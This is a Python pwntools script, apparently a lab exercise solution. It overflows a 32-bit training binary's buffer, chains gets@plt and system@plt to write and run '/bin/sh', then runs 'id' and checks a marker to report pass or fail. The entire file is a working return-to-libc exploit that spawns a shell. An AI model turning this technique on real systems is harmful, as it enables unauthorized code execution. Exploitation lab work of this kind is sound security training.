#!/usr/bin/env python3
# -*- coding: utf-8 -*-
from __future__ import annotations

import sys

from pwn import ELF, context, log, p32, process

context(arch="i386", os="linux", log_level="info")

BIN = "/root/lab2/targets/ex2a/ret2libc2"
OFFSET = 112

elf = ELF(BIN, checksec=False)
gets_plt = elf.plt["gets"]
system_plt = elf.plt["system"]
buf2 = elf.symbols["buf2"]

log.info(f"gets@plt   = {gets_plt:#x}")
log.info(f"system@plt = {system_plt:#x}")
log.info(f"buf2       = {buf2:#x}")

if list(elf.search(b"/bin/sh\x00")):
    log.warning("二进制里居然有 /bin/sh，与预期不符")

payload = b"".join(
    [
        b"A" * OFFSET,
        p32(gets_plt),
        p32(system_plt),
        p32(buf2),  # gets 的写入目标，同时兼作 system 的参数
        p32(buf2),
    ]
)

p = process(BIN)
p.recvuntil(b"What do you think ?")
p.sendline(payload)
p.sendline(b"/bin/sh")  # 这一行由 gets 写进 buf2
p.sendline(b"echo R2L2_PWNED_$((6*7))")
p.sendline(b"id")
p.sendline(b"exit")
out = p.recvall(timeout=5)
p.close()

text = out.decode("utf-8", "replace")
print(text)
ok = "R2L2_PWNED_42" in text
print("\n==== 结论 ====")
print(f"gets 写字符串 + system 执行 : {ok}")
print("RESULT: PASS" if ok else "RESULT: FAIL")
sys.exit(0 if ok else 1)
